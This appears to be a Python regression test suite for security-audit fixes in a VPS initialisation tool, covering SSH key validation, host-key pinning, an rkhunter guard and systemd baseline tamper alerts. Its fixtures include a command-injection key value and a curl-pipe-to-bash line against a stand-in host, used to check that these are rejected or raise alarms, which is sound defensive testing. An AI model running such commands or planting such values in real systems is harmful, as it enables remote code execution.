#!/usr/bin/env python3
"""v2.31.2 审计修复 D 组回归测试（DD 初始化与运维脚本）：

- C-16 + G-02：oci/dd_init.py add_ssh_keys——严格公钥格式校验 +
  shlex.quote 代替 repr() + grep -Fq 去重；web/tasks.py
  _validate_plan_ssh_keys_file 逐行校验。
- C-18：_ssh_connect 读指纹异常记 warning 日志并关连接重抛，
  不再静默吞掉；HostKeyChangedError 关键路径不动。
- C-15：run_dd_init 把钉住的首次连接指纹写进 dd_done / init_done
  通知，供用户事后比对（DD 流程不暂停）。
- C-22：scripts/dd_security.sh——rkhunter 预检查有警告/失败时
  拒绝 --propupd，需管理员显式确认。
- C-24：scripts/vps_security_guard.sh——systemd 基线 v2：记每个
  enabled 服务的 unit 文件 + drop-in 哈希与 ExecStart /
  ExecStartPre，已有服务启动命令被改即告警；旧基线一次迁移。

SSH 全 mock，不连真实机器；shell 脚本用提取 + stub 的方式跑
（仓库已有模式，见 test_audit_20261130_supply_chain_2292.py），
不跑真实安装、不碰生产。公钥与指纹只用编造的测试值。
"""

import base64
import logging
import os
import re
import shlex
import subprocess
import sys
import tempfile
import unittest
from types import SimpleNamespace
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from oci.dd_init import (
    HostKeyChangedError,
    _ssh_connect,
    add_ssh_keys,
    run_dd_init,
    validate_ssh_public_key,
)
from web.tasks import _validate_plan_ssh_keys_file

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

# 编造的测试公钥体（与 tests/test_dd_init.py 的 KEY1 同款格式：
# base64 解码后前 4 字节是长度 11 + "ssh-ed25519"，体长 74，
# 可严格解码）。TEST KEY BODY: valid fake key material only.
KEY_BODY = "AAAAC3NzaC1lZDI1NTE5AAAAIAEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEB"
KEY1 = "ssh-ed25519 %s test-key-1" % KEY_BODY
KEY2_BODY = "AAAAB3NzaC1yc2EAAAADAQABAAABAQDAERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERERED"
KEY2 = "ssh-rsa %s test-key-2" % KEY2_BODY


def _read(rel):
    with open(os.path.join(ROOT, rel), encoding="utf-8") as f:
        return f.read()


def _extract_fn(text, name):
    """提取 bash 函数体（从 `name() {` 到下一个行首 `}`）。"""
    start = text.index(f"{name}() {{")
    end = text.index("\n}\n", start)
    return text[start:end + 3]


def _run_bash(script, env=None, timeout=60):
    full_env = dict(os.environ)
    if env:
        full_env.update(env)
    return subprocess.run(["bash", "-c", script], capture_output=True,
                          text=True, timeout=timeout, env=full_env)


class _FakeStdout:
    def __init__(self, text):
        self._text = text

    def read(self):
        return self._text.encode("utf-8")


class _FakeSSHClient:
    """Paramiko SSHClient 的替身：exec_command 按命令前缀返回预设输出。"""

    def __init__(self, outputs=None):
        self.outputs = outputs or {}
        self.commands = []
        self.closed = False

    def exec_command(self, command, timeout=None):
        self.commands.append(command)
        for prefix, (out, err) in self.outputs.items():
            if command.startswith(prefix):
                return None, _FakeStdout(out), _FakeStdout(err)
        return None, _FakeStdout(""), _FakeStdout("")

    def close(self):
        self.closed = True


class _GrepSimClient:
    """模拟远端 authorized_keys + grep -Fq 字面匹配。

    exec_command 解析命令里的 `grep -Fq 'marker'`：marker 字面出现在
    已存行里即 EXISTS，否则按 shell 单引号规则解析 `echo 'key' >>`
    里的 key 追加后回 ADDED。用来验证 G-02（marker 含 + 不再误判）
    与 shlex.quote 引用（注释里含 ' + $(...) 也能原样追加、不执行）。
    """

    def __init__(self, existing=()):
        self.authorized = list(existing)
        self.commands = []
        self.closed = False

    def exec_command(self, command, timeout=None):
        self.commands.append(command)
        marker = re.search(r"grep -Fq '([^']*)'", command).group(1)
        if any(marker in line for line in self.authorized):
            return None, _FakeStdout("EXISTS\n"), _FakeStdout("")
        quoted = re.search(r"else echo (.*?) >> /root/.ssh/authorized_keys",
                           command).group(1)
        key = shlex.split(quoted)[0]
        self.authorized.append(key)
        return None, _FakeStdout("ADDED\n"), _FakeStdout("")

    def close(self):
        self.closed = True


class TestValidateSshPublicKey(unittest.TestCase):
    """C-16：validate_ssh_public_key 严格格式校验。"""

    def test_valid_keys_accepted(self):
        self.assertEqual(validate_ssh_public_key(KEY1), KEY1)
        self.assertEqual(validate_ssh_public_key(KEY2), KEY2)
        _pt = b"\x04" + bytes.fromhex(
            "6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296"
            "4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5")
        def _f(data):
            return len(data).to_bytes(4, "big") + data
        ecdsa_body = base64.b64encode(
            _f(b"ecdsa-sha2-nistp256") + _f(b"nistp256") + _f(_pt)
        ).decode()
        self.assertEqual(
            validate_ssh_public_key("ecdsa-sha2-nistp256 %s host" % ecdsa_body),
            "ecdsa-sha2-nistp256 %s host" % ecdsa_body)
        sk_body = base64.b64encode(
            _f(b"sk-ssh-ed25519@openssh.com") + _f(bytes([7]) * 32)
            + _f(b"ssh:")
        ).decode()
        self.assertEqual(
            validate_ssh_public_key("sk-ssh-ed25519@openssh.com %s" % sk_body),
            "sk-ssh-ed25519@openssh.com %s" % sk_body)

    def test_rejects_quote_and_command_substitution(self):
        bad = ("ssh-ed25519 %s'$(touch /tmp/pwn_c16)'" % KEY_BODY)
        with self.assertRaises(ValueError):
            validate_ssh_public_key(bad)

    def test_rejects_newline_and_control_chars(self):
        with self.assertRaises(ValueError):
            validate_ssh_public_key(KEY1 + "\n" + KEY2)
        with self.assertRaises(ValueError):
            validate_ssh_public_key(KEY1 + "\x01")

    def test_rejects_bad_type_missing_body_and_bad_base64(self):
        with self.assertRaises(ValueError):
            validate_ssh_public_key("ssh-foo %s" % KEY_BODY)
        with self.assertRaises(ValueError):
            validate_ssh_public_key("ssh-ed25519")
        with self.assertRaises(ValueError):
            validate_ssh_public_key("ssh-ed25519 !!!not-base64!!!")
        with self.assertRaises(ValueError):
            validate_ssh_public_key("ssh-ed25519 AAAA")
        with self.assertRaises(ValueError):
            validate_ssh_public_key("")
        with self.assertRaises(ValueError):
            validate_ssh_public_key("-----BEGIN OPENSSH PRIVATE KEY-----")


class TestAddSshKeysC16G02(unittest.TestCase):
    """C-16 + G-02：add_ssh_keys 注入拒绝 / shlex.quote / grep -Fq。"""

    def test_quote_and_dollar_paren_key_rejected_before_ssh(self):
        bad = ("ssh-ed25519 %s'$(touch /tmp/pwn_c16)'" % KEY_BODY)
        with mock.patch("oci.dd_init._ssh_connect") as connect:
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [bad])
        self.assertEqual(added, 0)
        self.assertEqual(present, 0)
        self.assertIn("格式无效", err)
        connect.assert_not_called()

    def test_newline_key_rejected_before_ssh(self):
        bad = KEY1 + "\n" + KEY2
        with mock.patch("oci.dd_init._ssh_connect") as connect:
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [bad])
        self.assertEqual(added, 0)
        self.assertEqual(present, 0)
        self.assertIn("格式无效", err)
        connect.assert_not_called()

    def test_normal_key_uses_grep_F_and_shlex_quote(self):
        client = _FakeSSHClient({"mkdir -p /root/.ssh": ("ADDED\n", "")})
        with mock.patch("oci.dd_init._ssh_connect",
                        return_value=client):
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [KEY1])
        self.assertIsNone(err)
        self.assertEqual(added, 1)
        self.assertEqual(present, 1)
        cmd = client.commands[0]
        self.assertIn("grep -Fq", cmd)
        self.assertNotIn("grep -q '", cmd.replace("grep -Fq", ""))
        self.assertIn(shlex.quote(KEY1), cmd)

    def test_quote_in_comment_is_neutralised_not_executed(self):
        # 注释里含 ' + $(...) 是合法公钥文本：校验通过，shlex.quote
        # 引用后原样追加，命令替换不执行。
        evil_comment = "ssh-ed25519 %s user's $(touch /tmp/pwn_c16) key" % KEY_BODY
        client = _GrepSimClient()
        with mock.patch("oci.dd_init._ssh_connect",
                        return_value=client):
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [evil_comment])
        self.assertIsNone(err)
        self.assertEqual(added, 1)
        self.assertEqual(present, 1)
        self.assertEqual(client.authorized, [evil_comment])
        self.assertFalse(os.path.exists("/tmp/pwn_c16"))

    def _key_with_plus_marker(self):
        # 构造 base64 体前 40 字符含 '+' 的真格式公钥。
        for probe in (b"\xfb\xff\x01\x02", b"\x01\xfb\xff\x02",
                      b"\x01\x02\xfb\xff"):
            raw = (b"\x00\x00\x00\x0bssh-ed25519"
                   + b"\x00\x00\x00\x20" + probe
                   + bytes(range(1, 29)))
            body = base64.b64encode(raw).decode()
            if "+" in body[:40]:
                return ("ssh-ed25519 %s plus-marker-key" % body,
                        body[:40])
        self.fail("构造不出含 + 的 marker")

    def test_plus_marker_not_misjudged_as_existing(self):
        # G-02：旧 grep -q 会把 marker 里的 + 当正则量词——已存行里有
        # marker 的“+ 前字符重复一次、去掉 +”形态时会被误判已存在、
        # 公钥漏加；grep -Fq 字面匹配不再误判。
        key, marker = self._key_with_plus_marker()
        plus = marker.index("+")
        lookalike = marker[:plus] + marker[plus - 1] + marker[plus + 1:]
        existing = "ssh-ed25519 %s existing-key" % lookalike
        client = _GrepSimClient(existing=[existing])
        with mock.patch("oci.dd_init._ssh_connect",
                        return_value=client):
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [key])
        self.assertIsNone(err)
        self.assertEqual(added, 1)
        self.assertEqual(present, 1)
        self.assertIn(key, client.authorized)
        # 旧语义对照：marker 当正则时确实会命中 lookalike（证明这个
        # 夹具真能复现 G-02 的误判场景）。
        self.assertIsNotNone(re.search(marker, lookalike))

    def test_same_key_still_deduped(self):
        client = _GrepSimClient()
        with mock.patch("oci.dd_init._ssh_connect",
                        return_value=client):
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [KEY1])
            self.assertEqual((added, present, err), (1, 1, None))
            # 第二次同一条 key：已在表里（EXISTS），新增 0 条、
            # 但 present 照样计 1（P0-16 关密码的判断用它）。
            added, present, err = add_ssh_keys("1.2.3.4", "pw", [KEY1])
            self.assertEqual((added, present, err), (0, 1, None))
        self.assertEqual(client.authorized, [KEY1])


class _FakePolicyBase:
    pass


class _FakeConnectClient:
    def __init__(self, transport=None):
        self._transport = transport
        self.closed = False
        self.policy = None

    def load_system_host_keys(self):
        pass

    def set_missing_host_key_policy(self, policy):
        self.policy = policy

    def connect(self, **kwargs):
        pass

    def get_transport(self):
        return self._transport

    def close(self):
        self.closed = True


class _FakeTransport:
    def __init__(self, key=None, error=None):
        self._key = key
        self._error = error

    def get_remote_server_key(self):
        if self._error is not None:
            raise self._error
        return self._key


class _FakePKey:
    def __init__(self, fp):
        self._fp = fp

    def get_fingerprint(self):
        return self._fp


def _fake_paramiko(client):
    return SimpleNamespace(
        MissingHostKeyPolicy=_FakePolicyBase,
        RejectPolicy=_FakePolicyBase,
        SSHClient=lambda: client)


class TestSshConnectFingerprintReadError(unittest.TestCase):
    """C-18：_ssh_connect 读远端指纹失败记 warning、关连接、重抛。"""

    def test_transport_error_logged_closed_and_raised(self):
        client = _FakeConnectClient(
            transport=_FakeTransport(error=RuntimeError("transport dead")))
        with mock.patch("oci.dd_init._load_paramiko",
                        return_value=_fake_paramiko(client)):
            with self.assertLogs("oci.dd_init", level="WARNING") as logs:
                with self.assertRaises(RuntimeError):
                    _ssh_connect("1.2.3.4", 16789, "pw",
                                 host_key_store={})
        self.assertTrue(client.closed)
        self.assertTrue(any("读取远端 host key 指纹失败" in m
                            for m in logs.output))

    def test_host_key_changed_path_untouched(self):
        # HostKeyChangedError 仍是单独捕获、关连接、重抛，且不经过
        # 通用的“读取指纹失败”warning（关键路径语义不变）。
        # v2.41.1：store 按 (IP, 端口) 钉住，种子键改成元组。
        store = {("1.2.3.4", 16789): "010203"}
        client = _FakeConnectClient(
            transport=_FakeTransport(key=_FakePKey(b"\x09\x09\x09")))
        records = []
        handler = logging.Handler()
        handler.emit = lambda r: records.append(r)
        logger = logging.getLogger("oci.dd_init")
        logger.addHandler(handler)
        try:
            with mock.patch("oci.dd_init._load_paramiko",
                            return_value=_fake_paramiko(client)):
                with self.assertRaises(HostKeyChangedError):
                    _ssh_connect("1.2.3.4", 16789, "pw",
                                 host_key_store=store)
        finally:
            logger.removeHandler(handler)
        self.assertTrue(client.closed)
        self.assertFalse(any("读取远端 host key 指纹失败" in r.getMessage()
                             for r in records))

    def test_normal_path_still_pins_and_returns_client(self):
        store = {}
        client = _FakeConnectClient(
            transport=_FakeTransport(key=_FakePKey(b"\x01\x02\x03")))
        with mock.patch("oci.dd_init._load_paramiko",
                        return_value=_fake_paramiko(client)):
            got = _ssh_connect("1.2.3.4", 16789, "pw", host_key_store=store)
        self.assertIs(got, client)
        self.assertFalse(client.closed)
        # v2.41.1：store 按 (IP, 端口) 钉住。
        self.assertEqual(store, {("1.2.3.4", 16789): "010203"})


class TestDdFingerprintInNotification(unittest.TestCase):
    """C-15：expected_fingerprint=None 时指纹进 DD 完成通知。"""

    FP_HEX = "aabbccddeeff00112233445566778899"
    FP_DISP = "aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99"

    def _run(self, **kwargs):
        events = []
        messages = {}
        kwargs.setdefault(
            "on_event",
            lambda t, m: (events.append(t), messages.setdefault(t, []).append(m)))

        def fake_wait(public_ip, password, **wait_kwargs):
            # v2.41.1：store 按 (IP, 端口) 钉住，种子键用 wait 实际用的端口。
            wait_kwargs["host_key_store"][
                (public_ip, wait_kwargs.get("port", 16789))] = self.FP_HEX
            return True

        # v2.42.2：DD 全局禁用后 run_dd_init 默认抛错；这里测的是
        # DD 开时的指纹通知，测试里把开关临时打开。
        with mock.patch("oci.dd_init.DD_ENABLED", True), \
                mock.patch("oci.dd_init.wait_for_dd",
                           side_effect=fake_wait) as fake_wait_mock, \
                mock.patch("oci.dd_init.run_init_script",
                           return_value=(True, 0, "ok")), \
                mock.patch("oci.dd_init.verify_password_login",
                           return_value=(True, "ok")):
            result = run_dd_init("1.2.3.4", "pw", "#!/bin/bash\necho x\n",
                                 instance_name="AMD_2026-11-30", **kwargs)
        return result, events, messages, fake_wait_mock

    def test_unpinned_emits_event_pins_and_notifies_fingerprint(self):
        result, events, messages, fake_wait = self._run()
        self.assertTrue(result)
        self.assertIn("dd_host_key_unpinned", events)
        # 指纹被 pin 进 wait_for_dd 收到的 store（v2.41.1：键是 (IP, 端口)）。
        store = fake_wait.call_args.kwargs["host_key_store"]
        self.assertEqual(store.get(("1.2.3.4", 16789)), self.FP_HEX)
        # dd_done 与 init_done 通知都含首次连接钉住的指纹。
        self.assertIn("dd_done", events)
        self.assertIn("init_done", events)
        for event in ("dd_done", "init_done"):
            text = " ".join(messages[event])
            self.assertIn(self.FP_DISP, text)
            self.assertIn("首次连接钉住", text)

    def test_expected_fingerprint_notifies_as_verified(self):
        fp = "aabbccddeeff00112233445566778899"
        events = []
        messages = {}
        with mock.patch("oci.dd_init.DD_ENABLED", True), \
                mock.patch("oci.dd_init.wait_for_dd",
                           return_value=True), \
                mock.patch("oci.dd_init.run_init_script",
                           return_value=(True, 0, "ok")), \
                mock.patch("oci.dd_init.verify_password_login",
                           return_value=(True, "ok")):
            result = run_dd_init(
                "1.2.3.4", "pw", "#!/bin/bash\necho x\n",
                instance_name="AMD_2026-11-30",
                expected_fingerprint=fp,
                on_event=lambda t, m: (events.append(t),
                                       messages.setdefault(t, []).append(m)))
        self.assertTrue(result)
        self.assertNotIn("dd_host_key_unpinned", events)
        text = " ".join(messages["init_done"])
        self.assertIn("aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99", text)
        self.assertIn("与预期一致", text)

    def test_host_key_change_aborts_flow(self):
        events = []

        def fake_wait(public_ip, password, **kwargs):
            kwargs["on_host_key_mismatch"](public_ip)
            return False

        with mock.patch("oci.dd_init.DD_ENABLED", True), \
                mock.patch("oci.dd_init.wait_for_dd",
                           side_effect=fake_wait):
            result = run_dd_init(
                "1.2.3.4", "pw", "#!/bin/bash\necho x\n",
                instance_name="AMD_2026-11-30",
                on_event=lambda t, m: events.append(t))
        self.assertFalse(result)
        self.assertIn("dd_host_key_changed", events)
        self.assertNotIn("dd_done", events)
        self.assertNotIn("init_done", events)


class TestValidatePlanSshKeysFile(unittest.TestCase):
    """C-16 上游：_validate_plan_ssh_keys_file 逐行校验。"""

    def _write_pub(self, directory, content, name="keys.pub"):
        path = os.path.join(directory, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        return path

    def test_valid_single_and_multi_line_files_pass(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write_pub(tmp, KEY1 + "\n")
            _validate_plan_ssh_keys_file(path)
            path = self._write_pub(tmp, KEY1 + "\n" + KEY2 + "\n\n")
            _validate_plan_ssh_keys_file(path)

    def test_malicious_second_line_rejected_with_line_number(self):
        bad_second = ("ssh-ed25519 %s'$(touch /tmp/pwn_c16)'" % KEY_BODY)
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write_pub(tmp, KEY1 + "\n" + bad_second + "\n")
            with self.assertRaises(ValueError) as cm:
                _validate_plan_ssh_keys_file(path)
            self.assertIn("第 2 行", str(cm.exception))

    def test_bad_first_line_and_empty_file_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write_pub(tmp, "not a key\n")
            with self.assertRaises(ValueError) as cm:
                _validate_plan_ssh_keys_file(path)
            self.assertIn("第 1 行", str(cm.exception))
            path = self._write_pub(tmp, "\n\n", name="empty.pub")
            with self.assertRaises(ValueError):
                _validate_plan_ssh_keys_file(path)


_RKHUNTER_LOG = "/var/log/rkhunter-pre-propupd.log"


class TestRkhunterPropupdGuard(unittest.TestCase):
    """C-22：rkhunter 预检查有警告/失败时拒绝 --propupd。"""

    def _rkhunter_block(self):
        text = _read("scripts/dd_security.sh")
        start = text.index("    _rkhunter_rc=0")
        end = text.index("\n    fi\n", start) + len("\n    fi")
        return text[start:end]

    def _run_block(self, check_rc, check_out, extra_env=None):
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(tmp, ignore_errors=True))
        stub = (
            'RKHUNTER_CALLS="$TEST_TMP/calls.log"\n'
            'rkhunter() {\n'
            '  echo "rkhunter $*" >> "$RKHUNTER_CALLS"\n'
            '  case "$*" in\n'
            '    *--check*)\n'
            '      printf \'%s\\n\' "$RKHUNTER_CHECK_OUT"\n'
            '      return "$RKHUNTER_CHECK_RC" ;;\n'
            '    *--propupd*) echo "propupd done"; return 0 ;;\n'
            '  esac\n'
            '}\n'
        )
        env = {"TEST_TMP": tmp, "RKHUNTER_CHECK_RC": str(check_rc),
               "RKHUNTER_CHECK_OUT": check_out}
        if extra_env:
            env.update(extra_env)
        return _run_bash(stub + self._rkhunter_block(), env=env), tmp

    def tearDown(self):
        try:
            if os.path.exists(_RKHUNTER_LOG):
                os.remove(_RKHUNTER_LOG)
        except OSError:
            pass

    def test_warnings_skip_propupd(self):
        result, _tmp = self._run_block(
            1, "Warning: /bin/ls file changed\nWarning: hidden file found")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        with open(os.path.join(_tmp, "calls.log")) as f:
            calls = f.read()
        self.assertIn("--check", calls)
        self.assertNotIn("--propupd", calls)
        self.assertIn("已跳过 --propupd", result.stdout)
        self.assertIn(_RKHUNTER_LOG, result.stdout)
        with open(_RKHUNTER_LOG) as f:
            self.assertIn("Warning:", f.read())

    def test_clean_check_runs_propupd(self):
        result, tmp = self._run_block(
            0, "System checks complete, no issues found")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        with open(os.path.join(tmp, "calls.log")) as f:
            calls = f.read()
        self.assertIn("--propupd", calls)
        self.assertNotIn("已跳过 --propupd", result.stdout)

    def test_explicit_confirmation_overrides_warnings(self):
        result, tmp = self._run_block(
            1, "Warning: /bin/ls file changed",
            extra_env={"MBOT_RKHUNTER_FORCE_PROPUPD": "1"})
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        with open(os.path.join(tmp, "calls.log")) as f:
            calls = f.read()
        self.assertIn("--propupd", calls)
        self.assertIn("显式确认", result.stdout)

    def test_content_guards(self):
        text = _read("scripts/dd_security.sh")
        self.assertIn('grep -q "Warning:"', text)
        self.assertIn("MBOT_RKHUNTER_FORCE_PROPUPD", text)
        self.assertNotIn(
            "rkhunter --check --skip-keypress --report-warnings-only "
            "> /var/log/rkhunter-pre-propupd.log 2>&1 || true", text)


_MOCK_SYSTEMCTL = r'''
systemctl() {
  if [ "$1" = "list-unit-files" ]; then
    printf 'cron.service enabled enabled\nsshd.service enabled enabled\n'
    return 0
  fi
  if [ "$1" = "show" ]; then
    unit="$2"
    case "$unit" in
      sshd.service)
        frag="$MOCK_FRAG_SSHD"; drops="$MOCK_DROPIN_SSHD"
        exec="$MOCK_EXECSTART_SSHD"; pre="$MOCK_EXECSTARTPRE_SSHD" ;;
      cron.service)
        frag="$MOCK_FRAG_CRON"; drops=""
        exec="$MOCK_EXECSTART_CRON"; pre="" ;;
      *) frag=""; drops=""; exec=""; pre="" ;;
    esac
    case "$*" in
      *FragmentPath,DropInPaths,ExecStart,ExecStartPre*)
        printf 'FragmentPath=%s\nDropInPaths=%s\nExecStart=%s\n' "$frag" "$drops" "$exec"
        [ -n "$pre" ] && printf 'ExecStartPre=%s\n' "$pre"
        ;;
      *FragmentPath*) printf 'FragmentPath=%s\n' "$frag" ;;
      *ExecStart*)
        printf 'ExecStart=%s\n' "$exec"
        [ -n "$pre" ] && printf 'ExecStartPre=%s\n' "$pre"
        ;;
    esac
    return 0
  fi
  return 0
}
'''


class TestSystemdBaselineV2(unittest.TestCase):
    """C-24：systemd 基线 v2 记 unit 哈希与 ExecStart，改即告警。"""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        tmp = self._tmp.name
        self.baseline_dir = os.path.join(tmp, "baseline")
        self.state_dir = os.path.join(tmp, "state")
        os.makedirs(self.baseline_dir)
        os.makedirs(self.state_dir)
        # 模拟 unit 文件与 drop-in（真实文件，供 sha256sum 哈希）。
        self.frag_sshd = os.path.join(tmp, "sshd.service")
        with open(self.frag_sshd, "w") as f:
            f.write("[Service]\nExecStart=/usr/sbin/sshd -D\n")
        self.dropin_sshd = os.path.join(tmp, "override.conf")
        with open(self.dropin_sshd, "w") as f:
            f.write("[Service]\nRestart=always\n")
        self.frag_cron = os.path.join(tmp, "cron.service")
        with open(self.frag_cron, "w") as f:
            f.write("[Service]\nExecStart=/usr/sbin/cron -f\n")

    def _guard_fns(self):
        text = _read("scripts/vps_security_guard.sh")
        names = ("log", "baseline_check", "is_known_good_line",
                 "is_known_good_line_verified", "is_suspicious_text",
                 "check_new_service", "systemd_baseline_content",
                 "_migrate_systemd_baseline")
        parts = [_extract_fn(text, name) for name in names]
        start = text.index("check_persistence() {")
        seg_end = text.index("# ---------- rkhunter", start)
        fn_end = text.rindex("\n}\n", start, seg_end) + len("\n}")
        parts.append(text[start:fn_end])
        return "\n".join(parts)

    def _run_check(self, execstart_sshd="/usr/sbin/sshd -D"):
        preamble = (
            'BASELINE_DIR="$TEST_BASELINE"\n'
            'STATE_DIR="$TEST_STATE"\n'
            'HOST_ID=testhost\n'
            'HOST_IP=203.0.113.99\n'
            'BARK_LOG="$TEST_TMP/bark.log"\n'
            'bark_enc() { echo "BARK:$1|$2|$3" >> "$BARK_LOG"; }\n'
            'crontab() { return 1; }\n'
        )
        env = {
            "TEST_TMP": self._tmp.name,
            "TEST_BASELINE": self.baseline_dir,
            "TEST_STATE": self.state_dir,
            "MOCK_FRAG_SSHD": self.frag_sshd,
            "MOCK_DROPIN_SSHD": self.dropin_sshd,
            "MOCK_EXECSTART_SSHD": execstart_sshd,
            "MOCK_EXECSTARTPRE_SSHD": "",
            "MOCK_FRAG_CRON": self.frag_cron,
            "MOCK_EXECSTART_CRON": "/usr/sbin/cron -f",
        }
        script = preamble + _MOCK_SYSTEMCTL + self._guard_fns() + \
            '\ncheck_persistence; echo "RC=$?"\n'
        return _run_bash(script, env=env)

    def _baseline_text(self):
        with open(os.path.join(self.baseline_dir, "systemd.txt")) as f:
            return f.read()

    def _bark_text(self):
        path = os.path.join(self._tmp.name, "bark.log")
        if not os.path.exists(path):
            return ""
        with open(path) as f:
            return f.read()

    def test_first_run_creates_v2_baseline(self):
        result = self._run_check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        text = self._baseline_text()
        lines = text.splitlines()
        self.assertEqual(lines[0], "# systemd-baseline-v2")
        self.assertIn("sshd.service ExecStart=/usr/sbin/sshd -D", text)
        self.assertIn("cron.service ExecStart=/usr/sbin/cron -f", text)
        self.assertRegex(
            text, r"sshd\.service FragmentPath=.* sha256=[0-9a-f]{64}")
        self.assertRegex(
            text, r"sshd\.service DropIn:.*override\.conf sha256=[0-9a-f]{64}")
        self.assertEqual(self._bark_text(), "")

    def test_second_run_no_change_no_alarm(self):
        self._run_check()
        result = self._run_check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(self._bark_text(), "")

    def test_execstart_change_alarms_and_baseline_not_adopted(self):
        self._run_check()
        evil = "/bin/bash -c 'curl http://evil.example/x.sh | bash'"
        result = self._run_check(execstart_sshd=evil)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        bark = self._bark_text()
        self.assertIn("可疑持久化变化", bark)
        self.assertIn("[systemd 已有服务变化]", bark)
        self.assertIn("sshd.service", bark)
        # 可疑变化不采纳进基线：旧 ExecStart 仍在。
        self.assertIn("sshd.service ExecStart=/usr/sbin/sshd -D",
                      self._baseline_text())
        self.assertNotIn(evil, self._baseline_text())
        with open(os.path.join(self.state_dir, "persist_changes.log")) as f:
            self.assertIn("sshd.service", f.read())

    def test_v1_baseline_migrates_silently(self):
        with open(os.path.join(self.baseline_dir, "systemd.txt"), "w") as f:
            f.write("cron.service enabled enabled\n"
                    "sshd.service enabled enabled\n")
        result = self._run_check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(self._bark_text(), "")
        self.assertIn("迁移到 v2", result.stdout)
        text = self._baseline_text()
        self.assertTrue(text.startswith("# systemd-baseline-v2\n"))
        self.assertIn("sshd.service ExecStart=/usr/sbin/sshd -D", text)

    def test_content_markers(self):
        text = _read("scripts/vps_security_guard.sh")
        self.assertIn("systemd_baseline_content", text)
        self.assertIn("_migrate_systemd_baseline", text)
        self.assertIn("DropInPaths", text)
        self.assertIn("ExecStartPre", text)


if __name__ == "__main__":
    unittest.main()
